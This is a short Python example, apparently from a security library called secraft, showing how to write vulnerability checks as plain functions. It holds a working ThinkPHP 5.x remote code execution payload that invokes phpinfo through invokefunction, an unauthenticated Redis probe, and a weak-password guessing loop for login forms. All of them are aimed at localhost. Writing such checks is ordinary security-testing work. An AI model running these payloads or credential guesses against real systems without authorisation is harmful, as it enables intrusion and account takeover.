"""Writing a PoC with secraft: no YAML, just Python.

nuclei's template language exists to serve its command line. Inside a script,
deciding whether a bug is there is normally three sentences of code, and you
already know how to debug those.
"""

import secraft as sec


def redis_unauth(host: str, port: int = 6379) -> bool:
    """Redis without authentication: PING, and +PONG means no password is set."""
    r = sec.raw.send(host, port, b"PING\r\n")
    return r.ok and "+PONG" in r.text


def thinkphp_rce(url: str) -> bool:
    """ThinkPHP 5.x command execution: phpinfo output means it fired."""
    # ThinkPHP namespaces use Windows-style backslashes, so the payload must
    # be a raw string (r"...") or "\t" would become a tab character.
    payload = (
        r"/index.php?s=/Index/\think\app/invokefunction"
        "&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1"
    )
    r = sec.http.get(url.rstrip("/") + payload)
    return r.ok and "PHP Version" in r.text


def weak_login(url: str):
    """Weak password on a login form: return the working pair, or None."""
    for user in ("admin", "root"):
        for pwd in ("admin", "123456", "admin888"):
            r = sec.http.post(url, data={"username": user, "password": pwd})
            if r.ok and "Welcome" in r.text:
                return {"user": user, "password": pwd}
    return None


if __name__ == "__main__":
    print("redis:", redis_unauth("127.0.0.1"))
    print("thinkphp:", thinkphp_rce("http://127.0.0.1"))
    print("weak login:", weak_login("http://127.0.0.1/login"))
    print(sec.log())
